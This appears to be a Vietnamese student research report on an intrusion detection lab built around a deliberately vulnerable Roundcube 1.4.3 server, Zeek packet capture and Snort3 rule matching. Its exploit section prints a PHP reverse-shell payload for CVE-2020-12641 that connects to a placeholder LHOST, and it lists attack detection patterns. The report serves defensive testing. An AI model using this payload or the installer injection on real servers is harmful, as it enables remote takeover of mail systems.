# BÁO CÁO HỆ THỐNG PHÁT HIỆN XÂM NHẬP (IDS)
## Giám sát và Phân tích Tấn công trên Roundcube Webmail 1.4.3

**Tác giả:** Phan Thanh Tùng
**Ngày:** 2026-03-09
**Phạm vi:** Nghiên cứu khoa học (NCKH)

---

## 1. TỔNG QUAN

Hệ thống được xây dựng nhằm **giám sát, thu thập, phân tích và phát hiện tấn công mạng** nhắm vào mail server Roundcube Webmail 1.4.3. Toàn bộ triển khai trên Docker, kết hợp 3 phương pháp phát hiện: network signature (Snort3), packet analysis (Zeek), và rule-based pattern matching.

### 1.1 Kiến trúc toàn hệ thống

```
┌──────────────────────────────────────────────────────────────────────────┐
│                        HỆ THỐNG IDS TỔNG THỂ                            │
│                                                                          │
│  ┌──────────────────────────────────────────────────────────────────┐   │
│  │                TẦNG MỤC TIÊU (Target Layer)                       │   │
│  │  Roundcube 1.4.3: Web(81) + SMTP(25/587) + IMAP(143/993)         │   │
│  │                 + MySQL + Rspamd + ClamAV + Redis                 │   │
│  └───────────────────────────┬──────────────────────────────────────┘   │
│                              │ Network Traffic                           │
│  ┌───────────────────────────▼──────────────────────────────────────┐   │
│  │                TẦNG THU THẬP (Collection Layer)                   │   │
│  │  [Zeek] shared network namespace → bắt raw packet trên eth0      │   │
│  └───────────────────────────┬──────────────────────────────────────┘   │
│                              │ Structured Logs                           │
│  ┌───────────────────────────▼──────────────────────────────────────┐   │
│  │                TẦNG PHÂN TÍCH (Analysis Layer)                    │   │
│  │  [Zeek Web UI]       Snort3 Rule Engine (4017 rules)              │   │
│  │  [an-logs]           Rule-based pattern matching                  │   │
│  └───────────────────────────┬──────────────────────────────────────┘   │
│                              │ Alerts & Reports                          │
│  ┌───────────────────────────▼──────────────────────────────────────┐   │
│  │                TẦNG HIỂN THỊ (Presentation Layer)                 │   │
│  │  Zeek Dashboard  → localhost:82  (Flask + Chart.js)               │   │
│  │  an-logs Report  → HTML / JSON file                               │   │
│  └──────────────────────────────────────────────────────────────────┘   │
└──────────────────────────────────────────────────────────────────────────┘
```

### 1.2 Thành phần hệ thống

| Thành phần | Thư mục | Công nghệ | Cổng |
|---|---|---|---|
| Roundcube Mail Server | `RoundCube_1.4.3/` | PHP 7.4 + Nginx + MySQL | 81, 25, 587, 143, 993 |
| Zeek Network IDS | `Zeek/` | Zeek + custom script | — |
| Zeek Web Dashboard | `Zeek/web/` | Flask + Snort3 | 82 |
| Log Analyzer | `an-logs/` | Python | CLI |
| Exploit Scripts | `exploit/` | Python | — |

---

## 2. THÀNH PHẦN 1: HỆ THỐNG MỤC TIÊU — ROUNDCUBE WEBMAIL 1.4.3

### 2.1 Kiến trúc Docker

```
roundcube_143/
├── web     → PHP-FPM 7.4 + Nginx           (port 81:80)
├── db      → MySQL                          (internal)
├── mta     → Postfix SMTP                   (port 25, 587)
├── mda     → Dovecot IMAP/POP3             (port 143, 993, 110, 995)
├── filter  → Rspamd spam filter             (internal)
├── virus   → ClamAV antivirus              (internal)
├── redis   → Session cache                  (internal)
└── ssl     → TLS certificate generation     (internal)
```

### 2.2 Đặc điểm kỹ thuật

- **Runtime:** PHP 7.4-fpm, PHP Imagick extension, xdebug 3.1.3
- **Web Server:** Nginx + supervisor
- **Docker network:** `extra_hosts: host.docker.internal:host-gateway` — cho phép container reach host machine
- **Quản lý admin:** `/webmail/manager/` (mailserver-admin 1.5.2)
- **Lỗ hổng có chủ đích:** Installer được bật (`/webmail/installer/`) để phục vụ thực nghiệm

### 2.3 Các cổng dịch vụ

| Dịch vụ | Cổng | Giao thức |
|---|---|---|
| Webmail UI | 81 | HTTP |
| SMTP | 25 | TCP |
| Mail Submission | 587 | STARTTLS |
| IMAP | 143 | STARTTLS |
| IMAPS | 993 | SSL |
| POP3 | 110 | TCP |
| POP3S | 995 | SSL |

---

## 3. THÀNH PHẦN 2: ZEEK IDS — THU THẬP VÀ PHÂN TÍCH MẠNG

### 3.1 Cơ chế bắt gói tin

Zeek chạy trong container riêng, **chia sẻ network namespace** với container Roundcube:

```yaml
# Zeek/docker-compose.yml
services:
  zeek:
    network_mode: "container:roundcube_143-web-1"
    cap_add:
      - NET_RAW    # tạo raw socket để bắt gói tin tầng network
      - NET_ADMIN  # bật chế độ promiscuous trên interface
    volumes:
      - zeek-logs:/opt/zeek/logs
    command: ["zeek", "-C", "-i", "eth0", "/opt/zeek/scripts/monitor.zeek"]
```

`network_mode: container:...` đặt Zeek "ngay bên trong" container Roundcube — toàn bộ traffic HTTP trên `eth0` đều hiện thị với Zeek mà không cần external tap hay mirror port.

### 3.2 Modules giao thức được nạp

```zeek
@load base/protocols/http     # method, URI, headers, status code, user-agent
@load base/protocols/conn     # IP nguồn/đích, port, duration, bytes
@load base/protocols/dns      # DNS queries, loại bản ghi, IP trả về
@load base/protocols/smtp     # người gửi/nhận, tiêu đề email
@load base/protocols/ssl      # TLS version, cipher suite, certificate
@load base/frameworks/logging # quản lý tạo file, định dạng TSV
@load base/files/extract      # trích xuất file từ HTTP/SMTP/FTP

redef HTTP::default_capture_password = T;   # ghi lại password trong HTTP Basic Auth
```

### 3.3 Module tùy chỉnh: HTTPPostBody

Zeek mặc định **không ghi nội dung POST body**. Module `HTTPPostBody` tự viết để bổ sung:

```
Luồng xử lý POST body:

  http_request()   ──► Phát hiện POST / PUT / PATCH
        │                Tạo record Info{} → lưu vào post_data[uid]
        ▼
  http_header()    ──► Ghi Content-Type và Host header vào record
        │
        ▼
  http_entity_data() ─► Nối từng chunk body (giới hạn 4KB tổng)
        │
        ▼
  http_end_entity() ──► Ghi vào http_post_body.log + xóa RAM
```

**Cấu trúc bản ghi log POST:**

| Trường | Kiểu | Mô tả |
|---|---|---|
| `ts` | time | Unix timestamp |
| `uid` | string | Connection ID (liên kết với conn.log) |
| `orig_h` | addr | IP client / attacker |
| `orig_p` | port | Cổng nguồn |
| `resp_h` | addr | IP server (Roundcube) |
| `resp_p` | port | Cổng đích (80) |
| `method` | string | POST / PUT / PATCH |
| `uri` | string | Endpoint được gọi |
| `host` | string | HTTP Host header |
| `content_type` | string | MIME type của body |
| `post_body` | string | Nội dung POST body (≤ 4 KB) |

**Events Zeek theo thứ tự:**

| Event | Khi nào | Hành động |
|---|---|---|
| `zeek_init` | Khởi động | Đăng ký stream log `http_post_body` |
| `http_request` | Nhận HTTP request | Nếu POST/PUT/PATCH → tạo record |
| `http_header` | Nhận header | Ghi Content-Type, Host |
| `http_entity_data` | Nhận chunk body | Nối vào `post_body` (≤ 4KB) |
| `http_end_entity` | Body hoàn chỉnh | Ghi log, xóa RAM |
| `http_reply` | Server trả response | Log status code, reason |
| `new_connection` | Kết nối TCP mới | Log nếu port 80 |
| `connection_state_remove` | Kết nối đóng | Log duration, bytes |

### 3.4 Các file log đầu ra

| File | Nội dung |
|---|---|
| `http.log` | Mọi HTTP request/response (method, URI, status, UA) |
| `http_post_body.log` | POST body content (module tùy chỉnh) |
| `conn.log` | Kết nối TCP/UDP, thời lượng, bytes |
| `dns.log` | DNS queries và responses |
| `ssl.log` | TLS sessions, cipher, certificate |
| `files.log` | File transfer qua HTTP |
| `mysql.log` | MySQL queries (nếu unencrypted) |
| `weird.log` | Bất thường giao thức do Zeek phát hiện |
| `reporter.log` | Thông báo nội bộ của Zeek |
| `packet_filter.log` | Thông tin BPF filter |

### 3.5 In realtime ra stdout

Zeek in log ra console để có thể xem ngay bằng `docker logs zeek-monitor`:

```
[New Connection]  172.19.0.1:52341 -> 172.19.0.4:80 (tcp)
[HTTP Request]    POST /webmail/installer/index.php HTTP/1.1 from 172.19.0.1:52341
[POST Body]       POST /webmail/installer/index.php from 172.19.0.1 -> Body: _im_convert_path=php...
[HTTP Response]   HTTP/1.1 200 OK from 172.19.0.4:80
[Connection Closed] 172.19.0.1:52341 -> 172.19.0.4:80 duration=0.23s orig_bytes=2048 resp_bytes=12840
```

---

## 4. THÀNH PHẦN 3: ZEEK WEB UI — SNORT3 RULE ENGINE + DASHBOARD

### 4.1 Kiến trúc Flask backend

```
Zeek/web/app.py  (769 dòng)

parse_zeek_log(filepath)
    ├── Đọc dòng #fields → tên cột
    ├── Đọc từng dòng data → split theo TAB
    ├── Convert Unix timestamp → datetime
    └── Trả về: list[dict]

SnortRuleEngine(rules_file)
    ├── _parse_rules()         → load 4017 rules từ file
    ├── _is_http_relevant()    → lọc còn 2318 HTTP rules
    ├── match_http_log(rows)   → so khớp http.log
    ├── match_post_log(rows)   → so khớp http_post_body.log
    └── _match_rule(rule, row) → logic matching

API Endpoints
    ├── GET /              → Dashboard UI
    ├── GET /api/stats     → Pipeline chính (parse + match + aggregate)
    ├── GET /api/alerts    → Danh sách alerts có filter
    ├── GET /api/log/<f>   → Đọc một file log raw
    ├── GET /api/logs      → Liệt kê log files
    └── GET /api/rule_stats → Thống kê bộ rules
```

### 4.2 Bộ luật Snort3 Community Rules

**Tổng số:** 4.017 rules
**Sau khi lọc HTTP:** ~2.318 rules

**Tiêu chí lọc:**
- Header chứa `$HTTP_PORTS` hoặc `$HTTP_SERVERS`
- Option `service:http`
- Modifiers: `http_uri`, `http_client_body`, `http_header`
- Classtype: `web-application-attack`, `web-application-activity`
- Keyword trong msg: `sql`, `xss`, `traversal`, `webapp`, `http`

**Cấu trúc một Snort rule:**
```
alert tcp $EXTERNAL_NET any -> $HTTP_SERVERS $HTTP_PORTS (
    msg:"SERVER-WEBAPP /etc/passwd file access attempt";
    content:"/etc/passwd", fast_pattern, nocase;
    service:http;
    classtype:attempted-recon;
    sid:1122; rev:16;
)
```

**Các trường được trích xuất:**

| Trường | Mô tả |
|---|---|
| `msg` | Mô tả tấn công |
| `content:"..."` | Chuỗi cần khớp (hỗ trợ hex `\|XX XX\|`) |
| `pcre:"/regex/"` | Regex pattern bổ sung |
| `sid` | Rule ID duy nhất |
| `classtype` | Phân loại tấn công |
| `nocase` | Không phân biệt hoa/thường |
| `http_uri` | Chỉ so khớp với URI |
| `http_client_body` | Chỉ so khớp với POST body |
| `http_header` | Chỉ so khớp với headers |

### 4.3 Quy trình matching

```
Với mỗi row trong Zeek log:

  1. Lấy các trường: uri, host, method, user_agent, body
  2. URL decode URI (phát hiện bypass: %2F → /, %27 → ')

  3. Duyệt qua 2318 HTTP rules:
     ├── Kiểm tra content patterns:
     │     http_uri         → so với uri
     │     http_client_body → so với post_body
     │     http_header      → so với user_agent + host
     │     (generic)        → so với tất cả fields
     │     nocase           → lowercased matching
     │
     ├── Kiểm tra PCRE regex:
     │     Áp dụng trên uri + post_body
     │     Flags: re.IGNORECASE, re.MULTILINE, re.DOTALL
     │
     └── Nếu TẤT CẢ content + pcre đều match → tạo Alert
         (dừng tại rule đầu tiên match để tránh spam)
```

### 4.4 Phân loại mức độ nghiêm trọng

| Mức | Classtype | Loại tấn công điển hình |
|---|---|---|
| **HIGH** | web-application-attack | SQLi, XSS, RFI, RCE, LFI |
| **HIGH** | attempted-admin | Truy cập panel admin trái phép |
| **HIGH** | shellcode-detect | Phát hiện shellcode |
| **HIGH** | trojan-activity | Hoạt động malware/trojan |
| **HIGH** | denial-of-service | DoS/DDoS |
| **MEDIUM** | attempted-recon | Dò quét cấu trúc hệ thống |
| **MEDIUM** | attempted-dos | Cố gắng DoS |
| **MEDIUM** | suspicious-login | Đăng nhập đáng ngờ |
| **MEDIUM** | network-scan | Scan port/service |
| **LOW** | misc-activity | Hoạt động khác |
| **LOW** | protocol-command-decode | Decode lệnh giao thức |

### 4.5 Dashboard Web UI (port 82)

**Trang Overview:**
- Stats cards: HTTP Requests / Connections / POST Requests / IDS Alerts / High Severity / Snort Rules / HTTP Rules Active
- Biểu đồ HTTP Methods (GET / POST / PUT / DELETE)
- Biểu đồ Status Codes (200 / 301 / 302 / 404 / 500)
- Biểu đồ Alerts by Category (classtype)
- Bảng Top URIs và Top IPs

**Trang IDS Alerts:**
- Filter theo severity (HIGH / MEDIUM / LOW) và search text
- Mỗi alert card hiển thị: badge severity, SID:rev, rule message, classtype, method + URI + body, IP nguồn, timestamp

**Trang Log Viewer:**
- Xem raw Zeek log files dạng bảng có thể tìm kiếm

---

## 5. THÀNH PHẦN 4: AN-LOGS — PHÂN TÍCH LOG OFFLINE

### 5.1 Tổng quan

CLI tool Python phân tích các file log đã lưu bằng rule-based pattern matching:

```bash
python main.py                           # Phân tích log
python main.py --html reports/out.html   # Xuất báo cáo HTML
python main.py --json reports/out.json   # Xuất báo cáo JSON
```

### 5.2 Rule-Based Detection

`RuleBasedDetector` khớp regex patterns cho từng loại log:

| Loại tấn công | Pattern điển hình | Nguồn log |
|---|---|---|
| SQL Injection | `UNION`, `OR 1=1`, `'--`, `DROP TABLE` | web_http |
| XSS | `<script`, `javascript:`, `onerror=` | web_http |
| Path Traversal | `../`, `%2e%2e`, `etc/passwd` | web_http |
| Command Injection | `; cmd`, `\| cmd`, `$(...)` | web_http |
| SMTP Auth Failure | `SASL LOGIN authentication failed` | mta |
| IMAP Brute Force | `auth_failed` event | mda |
| Spam | Rspamd score > threshold | filter |
| Virus | ClamAV detection | virus |

---

## 6. THÀNH PHẦN 5: EXPLOIT SCRIPTS — MÔI TRƯỜNG THỬ NGHIỆM

### 6.1 Mục đích

Các script tấn công dùng để **tạo ra traffic tấn công thực tế** trong môi trường lab, giúp:
- Kiểm tra khả năng phát hiện của hệ thống IDS
- Đánh giá tỷ lệ true positive / false negative

### 6.2 exploit/recon.py — Reconnaissance

Script trinh sát mục tiêu (chỉ dùng stdlib Python):

| Chức năng | Mô tả |
|---|---|
| `basic_info()` | Server headers, title trang |
| `dir_scan()` | Quét 30+ paths (multi-threaded, 15 workers) |
| `check_installer()` | Kiểm tra installer còn mở không |
| `extract_links()` | Trích xuất links và scripts |
| `check_known_files()` | robots.txt, .env, CHANGELOG |
| `detect_version()` | Phát hiện phiên bản Roundcube |

### 6.3 exploit/ex1.py — RCE Exploit (CVE-2020-12641, 499 dòng)

Khai thác lỗ hổng RCE trên Roundcube 1.4.3 thông qua `im_convert_path` injection:

```
1. Kiểm tra installer còn truy cập được không
2. Inject payload vào im_convert_path qua installer POST
3. Trigger xử lý ảnh → shell_exec(payload) → reverse shell
4. Interactive shell session
```

Payload chuẩn:
```php
php -r '$s=fsockopen("LHOST",LPORT);proc_open("/bin/sh -i",[0=>$s,1=>$s,2=>$s],$p);' #
```

---

## 7. LUỒNG DỮ LIỆU END-TO-END

### 7.1 Kịch bản: Tấn công RCE qua Installer

```
[Attacker: 192.168.202.28]
  │
  │ POST /webmail/installer/index.php
  │ _im_convert_path=php -r '...' #
  │
  ▼
[Roundcube Web Container - port 81]
  │ PHP viết vào config.inc.php
  │ Sau đó: image request → shell_exec() → reverse shell
  │
  ▼
[Zeek - shared network namespace]
  │ Bắt packet → http_request event
  │ → ghi vào http.log:
  │     ts=... method=POST uri=/webmail/installer/index.php
  │ → ghi vào http_post_body.log:
  │     body: _step=2&..._im_convert_path=php -r '...' #
  │
  ▼
[Zeek Web UI - port 82]
  │ parse_zeek_log(http_post_body.log)
  │ SnortRuleEngine.match_post_log():
  │   Rule SID:xxxx "PHP code injection in HTTP body"
  │   content:"php -r" → MATCH (http_client_body)
  │   classtype: web-application-attack → HIGH
  │
  ▼
[Dashboard Alert]
  🔴 HIGH | SID:xxxx | PHP Code Injection
  IP: 192.168.202.28 | POST /webmail/installer/index.php
  Body: _im_convert_path=php -r '...' #
```

### 7.2 Kịch bản: Path Traversal Detection

```
[Attacker] GET /webmail/../../etc/passwd
    │
    ▼
[Zeek] ghi http.log: uri=/webmail/../../etc/passwd
    │
    ▼
[Snort Rule Engine]
  URL decode → /webmail/../../etc/passwd
  Rule SID:1122 match:
    content:"/etc/passwd" nocase → URI chứa "/etc/passwd" ✓
  classtype: attempted-recon → MEDIUM
    │
    ▼
[Alert] 🟡 MEDIUM | SID:1122 | /etc/passwd file access attempt
```

### 7.3 Kịch bản: Brute Force IMAP

```
[Attacker] Thử login IMAP nhiều lần sai password
    │
    ▼
[Dovecot] Log: "auth failed: user=victim@domain rip=192.168.x.x"
    │
    ▼
[an-logs RuleBasedDetector]
  Regex match: "auth_failed" event → attack_type: brute_force
  severity: CRITICAL
    │
    ▼
[Report] CRITICAL - Brute Force IMAP từ IP 192.168.x.x
```

---

## 8. TỔNG HỢP PHƯƠNG PHÁP PHÁT HIỆN

| Phương pháp | Công cụ | Loại tấn công phát hiện | Realtime? |
|---|---|---|---|
| **Signature-based** | Snort3 Rules (4017 rules) | Known web attacks (SQLi, XSS, RFI, LFI, traversal) | Có (trên demand) |
| **Network packet analysis** | Zeek | HTTP anomalies, POST body injection | Có |
| **Rule-based pattern** | RuleBasedDetector (regex) | SMTP/IMAP brute force, spam, virus, web attacks | Không (offline) |

---

## 9. CÔNG NGHỆ VÀ THƯ VIỆN

| Layer | Công nghệ | Phiên bản |
|---|---|---|
| Container | Docker + Docker Compose | Latest |
| Network IDS | Zeek | zeek/zeek:latest |
| Web Backend | Python Flask | 3.1.0 |
| IDS Rules | Snort3 Community Rules | 4.017 rules (1.8 MB) |
| Mail Server | Roundcube Webmail | 1.4.3 |
| Web Server | Nginx + PHP-FPM | 7.4 |
| Database | MySQL | Latest |
| Spam Filter | Rspamd | Latest |
| Antivirus | ClamAV | Latest |
| Cache | Redis 7.0 | Alpine |
| Script Language | Python 3.x, Zeek DSL | — |

---

## 10. CẤU TRÚC THƯ MỤC DỰ ÁN

```
E:\DoiMay\NCKH\
│
├── Zeek/                              ← HỆ THỐNG GIÁM SÁT MẠNG
│   ├── docker-compose.yml             ← 2 containers: zeek + web-ui
│   ├── Dockerfile                     ← zeek/zeek:latest + tcpdump
│   ├── snort3-community.rules         ← 4017 rules (1.8 MB)
│   ├── test_snort_rules.sh            ← Test cases tấn công
│   ├── review.md                      ← Tài liệu kỹ thuật chi tiết
│   ├── diagram.html                   ← Sơ đồ quy trình 6 bước
│   ├── network-diagram.html           ← Sơ đồ kiến trúc mạng
│   ├── scripts/
│   │   └── monitor.zeek               ← Custom Zeek script (174 dòng)
│   ├── web/
│   │   ├── Dockerfile                 ← python:3.12-slim
│   │   ├── app.py                     ← Flask + Snort3 engine (769 dòng)
│   │   ├── requirements.txt           ← Flask==3.1.0
│   │   └── templates/index.html       ← Dashboard UI
│   └── logs/                          ← Zeek output (volume mount)
│       ├── http.log
│       ├── http_post_body.log
│       ├── conn.log, ssl.log, dns.log...
│
├── RoundCube_1.4.3/                   ← HỆ THỐNG WEBMAIL MỤC TIÊU
│   └── RoundCube_1.4.3/
│       ├── docker-compose.yml         ← 7 services (web+db+mta+mda+filter+virus+redis)
│       ├── web/Dockerfile             ← PHP 7.4-fpm + Nginx + xdebug
│       └── other-components/          ← db, mta, mda, filter, virus, ssl
│
├── an-logs/                           ← LOG ANALYZER OFFLINE
│   ├── main.py                        ← CLI entry point
│   ├── analyzer.py                    ← LogSecurityAnalyzer
│   ├── analyzers/
│   │   └── rule_based.py              ← RuleBasedDetector (regex)
│   ├── parsers/                       ← Format-specific parsers
│   └── report_generator.py            ← HTML/JSON report
│
└── exploit/                           ← ATTACK SCRIPTS (thực nghiệm)
    ├── recon.py                       ← Reconnaissance (135 dòng)
    ├── ex1.py                         ← RCE exploit CVE-2020-12641 (499 dòng)
    └── *.tiff                         ← Image files cho exploit
```

---

## 11. ĐIỂM MẠNH VÀ HẠN CHẾ

### 11.1 Điểm mạnh

| Điểm mạnh | Chi tiết |
|---|---|
| **Đa tầng phát hiện** | Kết hợp 3 phương pháp bổ sung nhau → giảm bỏ sót |
| **POST body capture** | Module Zeek tùy chỉnh phát hiện tấn công ẩn trong request body |
| **Passive monitoring** | Zeek không can thiệp vào Roundcube, không tạo overhead |
| **4017 Snort3 rules** | Phủ rộng các vector tấn công web đã biết |
| **Realtime + Offline** | Vừa có dashboard realtime (Zeek Web UI), vừa có CLI analyzer offline (an-logs) |
| **Dữ liệu đa nguồn** | Web log + SMTP + IMAP + Spam + Antivirus |
| **Portability** | Toàn bộ Docker, deploy dễ dàng |

### 11.2 Hạn chế

| Hạn chế | Chi tiết |
|---|---|
| **IDS, không phải IPS** | Chỉ phát hiện, không tự động block tấn công |
| **Giới hạn 4KB POST body** | Body lớn hơn bị cắt, có thể bỏ sót payload |
| **Không decrypt HTTPS** | Chỉ monitor HTTP plaintext |
| **an-logs là offline** | Không phản hồi realtime như Zeek Web UI |

---

## 12. KẾT LUẬN

Hệ thống IDS được thiết kế theo mô hình **Defense in Depth** với 3 lớp phát hiện bổ sung cho nhau:

```
┌─────────────────────────────────────────────────────┐
│  Snort3 Signatures  → Known attacks (4017 rules)     │
│  Zeek + POST body   → Network-level visibility       │
│  Rule-based regex   → Log pattern matching           │
└─────────────────────────────────────────────────────┘
```

Roundcube Webmail 1.4.3 được chọn làm môi trường thực nghiệm vì tồn tại lỗ hổng RCE đã biết (CVE-2020-12641 qua `im_convert_path`), cho phép tạo ra traffic tấn công thực tế đa dạng (recon, config injection, command execution, reverse shell) để kiểm tra và cải thiện khả năng phát hiện của toàn bộ hệ thống IDS.

---

*Báo cáo phục vụ mục đích nghiên cứu khoa học — NCKH 2026*
